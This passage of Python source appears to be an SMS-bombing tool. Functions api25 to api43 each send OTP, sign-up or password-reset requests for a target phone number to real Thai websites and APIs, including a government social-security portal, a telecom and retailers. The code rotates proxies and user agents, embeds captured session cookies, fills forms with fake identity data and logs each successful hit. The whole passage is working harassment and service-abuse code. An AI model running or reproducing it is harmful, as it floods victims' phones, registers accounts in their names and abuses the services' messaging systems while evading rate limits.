      "siebelCustomerTypeId": "710",
      "acceptTermAndCondition": "true",
      "hasSeenConsent": "false",
      "locale": "th_TH"
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api25(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    'https://www.sso.go.th/wpr/MEM/terminal/ajax_send_otp',
    headers={
      "User-Agent":
      "Mozilla/5.0 (Linux; Android 10; Redmi 8A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Mobile Safari/537.36",
      "Content-Type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "X-Requested-With":
      "XMLHttpRequest",
      "Cookie":
      "sso_local_storeci_sessions=KHj9a18RowgHYWbh71T2%2FDFAcuC2%2FQaJkguD3MQ1eh%2FlwrUXvpAjJgrm6QKAja4oe7rglht%2BzO6oqblJ4EMJF4pqnY%2BGtR%2F0RzIFGN0Suh1DJVRCMPpP8QtZsF5yDyw6ibCMf2HXs95LvAMi7KUkIeaWkSahmh5f%2F3%2FqcOQ2OW5yakrMGA1mJ5upBZiUdEYNmxUAljcqrg7P3L%2BGAXxxC2u1bO09Oz4qf4ZV9ShO0gz5p5CbkE7VxIq1KUrEavn9Y%2BarQmsh1qIIc51uvCev1U1uyXfC%2F9U7uRl7x%2FVYZYT2pkLd3Q7qnZoSNBL8y9wge8Lt7grySdVLFhw9HB68dTSiOm1K04QhdrprI7EsTLWDHTgYmgyTQDuz63YjHsH5MUVanlfBISU1WXmRTXMKbUjlcl0LPPYUR9KWzrVL7sXcrCX%2FfUwLJIU%2F7MTtDYUx39y1CAREM%2F8dw7AEjcJAOA%3D%3D684b65b9b9dc33a3380c5b121b6c2b3ecb6f1bec; PHPSESSID=1s2rdo0664qpg4oteil3hhn3v2; TS01ac2b25=01584aa399fbfcc6474d383fdc1405e05eaa529fa33e596e5189664eb7dfefe57b927d8801ad40fba49f0adec4ce717dd5eabf08d7080e2b85f34368a92a47e71ef07861a287c40da15c0688649509d7f97eb2c293; _ga=GA1.3.1824294570.1636876684; _gid=GA1.3.1832635291.1636876684"
    },
    data=
    f"dCard=1358231116147&Mobile={phone}&password=098098Az&repassword=098098Az&perPrefix=Mr.&cn=Dhdhhs&sn=Vssbsh&perBirthday=5&perBirthmonth=5&perBirthyear=2545&Email=nickytom5879%40gmail.com&otp_type=OTP&otpvalue=&messageId=REGISTER",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api26(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.tgfone.com/signin/verifylforgot",
    headers={
      "user-agent":
      generate_user_agent(),
      "content-type":
      "application/x-www-form-urlencoded",
      "accept":
      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
      "cookie":
      "_gcl_au=1.1.491392800.1657955935;_gid=GA1.2.1244336456.1657955937;_fbp=fb.1.1657955937500.30844796;G_ENABLED_IDPS=google;PHPSESSID=d42c517cc5234d40c44310c39e2212d464e2b18a;_ga_1QLSWVZFZ2=GS1.1.1657955937.1.1.1657956238.0;_ga=GA1.2.160165897.1657955937;_gat_gtag_UA_163796127_1=1"
    },
    data=f"forgot_name={phone}",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api27(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  SEND = ru.Session()
  API_WEB = SEND.get('https://app.khonde.com/register',
                     headers={
                       "User-Agent": generate_user_agent()
                     }).text
  SEND_TOKEN = bs(API_WEB, 'html.parser')
  TOKEN = SEND_TOKEN.find("meta", attrs={"name": "csrf-token"})
  r = SEND.get(
    f'https://app.khonde.com/requestOTP/{phone}',
    headers={
      "X-XSRF-TOKEN":
      TOKEN['content'],
      "User-Agent":
      generate_user_agent(),
      "Cookie":
      "_gid=GA1.2.1429375693.1657960248; _gac_UA-74972330-26=1.1657960248.CjwKCAjww8mWBhABEiwAl6-2RVYe9XsjIIksM_BccLyzFFDX8T_YVTKKPOe2Q0BPyoTwjuzYwh6EyBoCN7wQAvD_BwE; _gat_gtag_UA_74972330_26=1; _fbp=fb.1.1657960248320.1708448457; _tt_enable_cookie=1; _ttp=da5ea560-0a16-4bc0-90d1-3ddd1fc73db4; XSRF-TOKEN=eyJpdiI6IisyMWw5ZnhaS2JXV3FmR3dyV0JGdVE9PSIsInZhbHVlIjoiQnNLQjh6dExTdmh5ZnJZeHNjNkkzd3dMMHpXV1dZV2hROXYyV0NMSnZpOWdQeFdqRU9RQ3Y4M2Y1aXk5Y1QvcFM1V2N0MG9oRUkxQUU3TlFESDlVU21Qa2JMMmxqRHBISFRsOXZGaFVMVGY0ZW1idysrWUVlNTFQWDYvQ1NSWFgiLCJtYWMiOiI1ODRiNTRmOGJkMzRjMzE1YmUxMmQ2Y2NkZWRhOGQ5ZDkwM2MxYWNjMmVmOTk2MzE4MmYzYmQ3ZWFiYWQ1ZjBlIn0%3D; khonde_session=eyJpdiI6IlMyNmpkRWl4NTh1emFLRWNiL0k2ZlE9PSIsInZhbHVlIjoiSEUzNGNnMVFwNGxJNTZVNmVzMWtrQk82NDZ0eGM1ckxrK3VVS1BWZ1NOMDlmbWl5RXdpa2dDMzQrdzIvMkRZeFpwa2dGamdGcFYwcVZWVjhFSjg2elZ1OUFxTWhuV3hIZlV2cFVIVW9VMnBCUEIxVUV6MVp1Y3JPb3JBOXFZeCsiLCJtYWMiOiJiYzM2ZDVhOWFiOTY3NTAyN2RhYTI1NWYwYjZhY2RmYTgxNWRmOGJkOWJhYjcyMGVhYzU0MjE4NGYxYjdlMTU4In0%3D; _ga_X6J1S6LV1V=GS1.1.1657960251.1.0.1657960251.60; _ga=GA1.1.1429094721.1657960248"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api28(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://gamingnation.dtac.co.th/api/otp/request",
    headers={
      "User-Agent":
      generate_user_agent(),
      "Cookie":
      "auth.strategy=local; i18n_redirected=th; _gcl_au=1.1.265124296.1661273714; _ga=GA1.3.1857579863.1661273717; _gid=GA1.3.1514915490.1661273717; _fbp=fb.2.1661273718125.787639535; _tt_enable_cookie=1; _ttp=7e4a2162-1ab4-41a0-8b77-e1188cda6a3a; _hjSessionUser_2510409=eyJpZCI6ImVkM2I0OWU2LTBjODQtNWU1ZC04OWIzLTZlMjk5NGFhMWE3NCIsImNyZWF0ZWQiOjE2NjEyNzM3MTc5MzcsImV4aXN0aW5nIjpmYWxzZX0=; _hjFirstSeen=1; _hjIncludedInSessionSample=0; _hjSession_2510409=eyJpZCI6IjA4YjEyYTNlLTExNjgtNDNlMS05NTVmLWMyMWY2OTU5MGFiYyIsImNyZWF0ZWQiOjE2NjEyNzM3MTgzMTksImluU2FtcGxlIjpmYWxzZX0=; _hjAbsoluteSessionInProgress=0; _gat_UA-16732483-1=1"
    },
    json={
      "template": "register",
      "phone_no": phone
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api29(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post("https://api-sso.ch3plus.com/user/request-otp",
                    headers={'user-agent': generate_user_agent()},
                    json={
                      "tel": phone,
                      "type": "login"
                    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api30(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.cmtrade.com/api/v2/account/sms/code",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
      "cookie":
      "utm_source=GoogleSEM3; _ga=GA1.2.217747635.1664304861; _gac_UA-204031796-1=1.1664304861.EAIaIQobChMIkIuq29K1-gIVwRErCh1xrgqNEAAYAiAAEgLxKPD_BwE; _gid=GA1.2.2032034977.1664304861; _gat_gtag_UA_204031796_1=1; _gac_UA-204031796-2=1.1664304861.EAIaIQobChMIkIuq29K1-gIVwRErCh1xrgqNEAAYAiAAEgLxKPD_BwE; _gat_gtag_UA_204031796_2=1; _ga_39RBNN0V78=GS1.1.1664304861.1.0.1664304862.0.0.00",
      "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
      "accept": "application/json, text/javascript, */*; q=0.01"
    },
    data=f"phone={phone}&countryCode=66&countryId=Thailand&type=mobile",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api31(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  SEND = Session()
  API_WEB = SEND.get('https://www.bigthailand.com/login',
                     headers={
                       "user-agent": generate_user_agent()
                     }).text
  SEND_TOKEN = bs(API_WEB, 'html.parser')
  TOKEN = SEND_TOKEN.find("input", attrs={"name": "auth._token.local"})
  r = SEND.post(
    "https://www.bigthailand.com/authentication-service/user/OTP",
    headers={
      "user-agent":
      generate_user_agent(),
      "authorization":
      f"Bearer {TOKEN}['value']",
      "content-type":
      "application/json;charset=UTF-8",
      "cookie":
      f"""auth.strategy=local; auth._token.local=Bearer%20{TOKEN}['value]; _pk_ref.564990563.2c0e=%5B%22google%22%2C%22%22%2C1664004463%2C%22https%3A%2F%2Fwww.google.com%2F%22%5D; _pk_ses.564990563.2c0e=*; _gcl_au=1.1.1986299425.1664004463; _cdp_cfg=1; _asm_visitor_type=n; _ac_au_gt=1664004464356; _gid=GA1.2.681823710.1664004464; _gat_UA-165856282-1=1; popupTimeStamp=%7B%22popupIdx%22%3A0%2C%22expiredAt%22%3A%222022-09-24T07%3A57%3A43.685Z%22%7D; _asm_uid=890390276; cdp_session=1; _fbp=fb.1.1664004464406.202179650; _ga=GA1.2.2004890464.1664004464; _gac_UA-165856282-1=1.1664004466.Cj0KCQjw1bqZBhDXARIsANTjCPJYsw6vOZXFPznA9K3T9a7DJPSigqMeogNJR_toRTt9mJVPQifKu9IaAuM3EALw_wcB; isiframeenabled=true; _tt_enable_cookie=1; _ttp=fb53a55e-7e89-482c-8dcc-7d65cc3a9d43; _gcl_aw=GCL.1664004467.Cj0KCQjw1bqZBhDXARIsANTjCPJYsw6vOZXFPznA9K3T9a7DJPSigqMeogNJR_toRTt9mJVPQifKu9IaAuM3EALw_wcB; bigthailand-_zldp=OM%2F3Rx7iTnXlJ%2BG06WL7xCVOFTKwr0NmKdBzRqdYXCGLMGKJRuNpNfzZ9I3mvVMsodoRkLyJC2Y%3D; bigthailand-_zldt=93ed1974-6077-46c9-80b4-5d8af7b21d11-2; _ga_80VN88PBVD=GS1.1.1664004463.1.1.1664004470.53.0.0; _pk_id.564990563.2c0e=0.1664004463.1.1664004484.1664004463.; _ac_client_id=890389481.1664004485; _ac_an_session=zmzmzmzjzmzgzmzmzizjzdzrzqzjzgzrzqznzrzizdzizlzlznzjzjznznzrzmzdzizdzizlzlznzjzjznznzrzmzdzizlzlznzjzjznznzrzmzdzizdzgzjzizdzjzd2h25zdzgzdznzkzmzqzrzd; au_id=890389481; OptanonAlertBoxClosed=2022-09-24T07:28:08.466Z; OptanonConsent=isGpcEnabled=0&datestamp=Sat+Sep+24+2022+14%3A28%3A08+GMT%2B0700+(%E0%B9%80%E0%B8%A7%E0%B8%A5%E0%B8%B2%E0%B8%AD%E0%B8%B4%E0%B8%99%E0%B9%82%E0%B8%94%E0%B8%88%E0%B8%B5%E0%B8%99)&version=6.33.0&isIABGlobal=false&hosts=&consentId=47109f59-44b2-40f3-b0c9-4e0b0c8cd8a9&interactionCount=1&landingPath=NotLandingPage&groups=C0001%3A1%2CC0003%3A1%2CC0004%3A1%2CC0002%3A1%2CC0007%3A1"""
    },
    json={
      "locale": "th",
      "phone": f"+66{phone[1:]}",
      "email": "asjfgyfg2@hbsfsdf.sdf",
      "userParams": {
        "buyerName": "sfiushjud fusdhfus",
        "activateLink": "www.google.com"
      }
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api32(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://cognito-idp.ap-southeast-1.amazonaws.com/",
    headers={
      "user-agent":
      "Mozilla/5.0 (Linux; Android 10; Redmi 8A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Mobile Safari/537.36",
      "content-type": "application/x-amz-json-1.1",
      "x-amz-target": "AWSCognitoIdentityProviderService.SignUp",
      "x-amz-user-agent": "aws-amplify/0.1.x js",
      "referer": "https://www.bugaboo.tv/members/signup/phone"
    },
    json={
      "ClientId":
      "6g47av6ddfcvi06v4l186c16d6",
      "Username":
      f"+66{phone[1:]}",
      "Password":
      "098098Az",
      "UserAttributes": [{
        "Name": "name",
        "Value": "Dbdh"
      }, {
        "Name": "birthdate",
        "Value": "2005-01-01"
      }, {
        "Name": "gender",
        "Value": "Male"
      }, {
        "Name": "phone_number",
        "Value": f"+66{phone[1:]}"
      }, {
        "Name": "custom:phone_country_code",
        "Value": "+66"
      }, {
        "Name": "custom:is_agreement",
        "Value": "true"
      }, {
        "Name": "custom:allow_consent",
        "Value": "true"
      }, {
        "Name": "custom:allow_person_info",
        "Value": "true"
      }],
      "ValidationData": []
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api33(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = post(
    "https://www.vegas77slots.com/auth/send_otp",
    data=
    f"phone={phone}&otp=&password=&bank=&bank_number=&full_name=&ref=21076",
    headers={
      "content-type": "application/x-www-form-urlencoded",
      "user-agent":
      "Mozilla/5.0 (Linux; Android 5.1.1; A37f) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.74 Mobile Safari/537.36",
      "cookie": "vegas77slots=pj5kj4ovnk2fao1sbaid2eb76l1iak7b"
    })
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api34(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://ocs-prod-api.makroclick.com/next-ocs-member/user/register",
    json={
      "username": phone,
      "password": "6302814184624az",
      "name": "0903281894",
      "provinceCode": "28",
      "districtCode": "393",
      "subdistrictCode": "3494",
      "zipcode": "40260",
      "siebelCustomerTypeId": "710",
      "acceptTermAndCondition": "true",
      "hasSeenConsent": "false",
      "locale": "th_TH"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api35(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.msport1688.com/auth/otp_sender",
    headers={
      "content-type":
      "application/x-www-form-urlencoded",
      "cookie":
      "msp_ss_client=nin5curi8elq4364dlslffs5ennnv8oo; _ga=GA1.1.867791689.1664019874; _ga_1YLLB0C2FF=GS1.1.1664019873.1.1.1664019875.0.0.0",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36"
    },
    data=f"phone={phone}&otp=&password=&bank=&bank_number=&full_name=&ref=",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api36(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post("https://api.1112delivery.com/api/v1/otp/create",
                    headers={
                      "content-type": "application/json;charset=UTF-8",
                      "user-agent": generate_user_agent(),
                      "accept": "application/json, text/plain, */*"
                    },
                    json={
                      "phonenumber": phone,
                      "language": "th"
                    },
                    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api37(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f"https://app.iship.cloud/api/ant/request-otp/{phone}",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
      "cookie":
      "_fbp=fb.1.1664699330289.47112595; XSRF-TOKEN=eyJpdiI6Ijk3cVRMUndzZ2FUME8wV2VzRXFaWWc9PSIsInZhbHVlIjoiQjRkNzlNYXR2TWtSWmNySlFYVjBoQk80RGJMR215RXVFUjRuMTFNYm5ocGRDRmNGcHNjWmpOeUdnOWlPbmFhVXA5eG1LUlB2SVZEMjRFWEVITTRZV1hzZUtZenArenZjK0R3UE5OTUdTQkVWUG1tYmkrTG1NWWFiTUZOZ1NRMlIiLCJtYWMiOiI3Y2M1OGJkMzg2MzZkZDYwNjlmNjNkMmFkYWZlZDVkNjliZGJjMjUwN2MyMjJmYzgxODE3ZGYxOWY1NWU4MzhlIiwidGFnIjoiIn0%3D; iship_session=eyJpdiI6IjdueEZQTU5Kc0FXZ0hjeVF0L2s2WVE9PSIsInZhbHVlIjoidHNzZ1RINDhta1BnUkFic29hdFlMNU8zVWt0MGZYbUVMb1Q0ZjM0OVR5cFlSbE01NlNuMWRoeGF4SldiVHN3U3JFZWg5dnJvMEZHbnF6cnlNdG45SmZjSGxqRkNRN0w0T3oyclBHc09ZM2svd3VZZkl4TG9NRHFLMTIxeGhvd2oiLCJtYWMiOiJhMTBjZThjNGU5M2Y0NjM1MTQ4ZTI4MGFmMzkxMmQ4ZmY0NjljNGM5YjBkZWZkMGIxYTM5Y2Y5MDgyNWZkOTk1IiwidGFnIjoiIn0%3D; _gcl_au=1.1.1744992984.1664699333; _ga_5H8RG35JM3=GS1.1.1664699330.1.1.1664699332.0.0.0; _gid=GA1.2.1851918371.1664699333; _gat_UA-208577766-1=1; _ga=GA1.1.1543229521.1664699330; _ga_9QF6J7SNMX=GS1.1.1664699332.1.0.1664699332.0.0.0"
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api38(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://chobrod.com/register",
    headers={
      "content-type":
      "application/x-www-form-urlencoded; charset=UTF-8",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
      "x-requested-with":
      "XMLHttpRequest",
      "sec-fetch-site":
      "same-origin",
      "sec-fetch-mode":
      "cors",
      "sec-fetch-dest":
      "empty",
      "cookie":
      ".AspNetCore.Antiforgery.9TtSrW0hzOs=CfDJ8AbF96Heci1NnsIpfhXCcZq_1dcnjr3wJH7IbyuvXx7JO98q0olmE5QQ09sRX3ts4f0snXBgp8hKG68ehlSJxRKG2BLY2Wj9z-AV6rmiU8RDNlEhHozm-R_ZGKSEbQSycbX455ffFuyBSw7fAUE-9M8; CHOBROD_SERVERID=051_30886; referrerCheckingGA=https://www.google.com/; _ga=GA1.2.684081299.1664700698; _gid=GA1.2.1610639645.1664700698; _gat_UA-88971742-1=1; sidchobrod=m08SOd7CyVuruAdw6iJ6fiZ9Sdm1V90G; usidchobrod=EENsATLoK7OnvSeYvnOuhOEJfl2zllCK; G_ENABLED_IDPS=google; _fbp=fb.1.1664700699743.423276722; GuildId=615af95c-99ca-48ba-bf8c-39a6638a708e; _ga_D11BPJ59QV=GS1.1.1664700697.1.1.1664700735.0.0.0"
    },
    data=
    f"ReturnUrl=%2F&UserName={phone}&Displayname=asssdad+sadass&CityId=1&&Captcha=F9UR",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api39(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = get(
    f"https://bkk-api.ks-it.co/Vcode/register?country_code=66&phone={phone}&sms_type=1&user_type=2&app_version=4.3.25&device_id=79722530562d973f&app_device_param=%7B%22os%22%3A%22Android%22%2C%22app_version%22%3A%224.3.25%22%2C%22model%22%3A%22A37f%22%2C%22os_ver%22%3A%225.1.1%22%2C%22ble%22%3A%220%22%7D&language=th&token="
  )
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api40(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://api.fairdee.co.th/profile/request-otp",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
      "cookie":
      "mp_184c9deb723214f5772e9320157cb5b9_mixpanel=%7B%22distinct_id%22%3A%20%22183bbb5007ddf-0261f79d6d1bad-5771031-1fa400-183bbb5007e6f9%22%2C%22%24device_id%22%3A%20%22183bbb5007ddf-0261f79d6d1bad-5771031-1fa400-183bbb5007e6f9%22%2C%22%24search_engine%22%3A%20%22google%22%2C%22%24initial_referrer%22%3A%20%22https%3A%2F%2Fwww.google.com%2F%22%2C%22%24initial_referring_domain%22%3A%20%22www.google.com%22%7D; WZRK_G=a566c075343f4d118e2b0f35111f6f22; WZRK_S_69W-676-R46Z=%7B%22p%22%3A1%2C%22s%22%3A1665301546%2C%22t%22%3A1665301545%7D; _ga=GA1.3.837932271.1665301552; _gid=GA1.3.1240970639.1665301552; _gat=1; _gcl_au=1.1.1486581940.1665301553; _gat_gtag_UA_116460668_3=1; ajs_anonymous_id=578a9b90-fec5-409e-9b9e-60461e79d2a8; _fbp=fb.2.1665301553007.478015998",
      "accept": "application/json, text/plain, */*"
    },
    json={
      "username": phone,
      "username_type": "phone",
      "intent": "signup",
      "is_email_otp": 'false'
    },
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api41(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://admin-api.24fix.tech/auth/otp/request",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36"
    },
    json={"phoneNumber": phone},
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api42(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.post(
    "https://www.ctrueshop.com/member.php?page=25&type=9",
    headers={
      "accept":
      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
      "content-type":
      "application/x-www-form-urlencoded",
      "cookie":
      "PHPSESSID=1po9v1nrrem5fr8co6urk37lv1; _gcl_au=1.1.867007754.1665302231; _ga=GA1.2.1978432786.1665302231; _gid=GA1.2.1842911343.1665302231; _gat_gtag_UA_19183081_1=1; __sdwc=0978bae8-1717-4f1b-9f1a-dcf9dce81fa8; rchatbox:checkCrossOriginWebdata=1665302236917",
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36"
    },
    data=f"tel1={phone}&affiliate=2&social=",
    proxies={'http': 'http://' + random.choice(s)})
  if r.status_code == 200 or r.status_code == 201:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[32mRequest Success | {r.status_code}"
    )
  else:
    print(
      f"\x1b[31m[\x1b[00m{ok}\x1b[31m] \x1b[00m: \x1b[31mRequest False   | {r.status_code}"
    )


def api43(phone):
  da = datetime.datetime.now()
  ok = da.strftime("%H:%M:%S")
  r = requests.get(
    f"https://app.iship.cloud/api/ant/request-otp/{phone}",
    headers={
      "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
      "cookie":
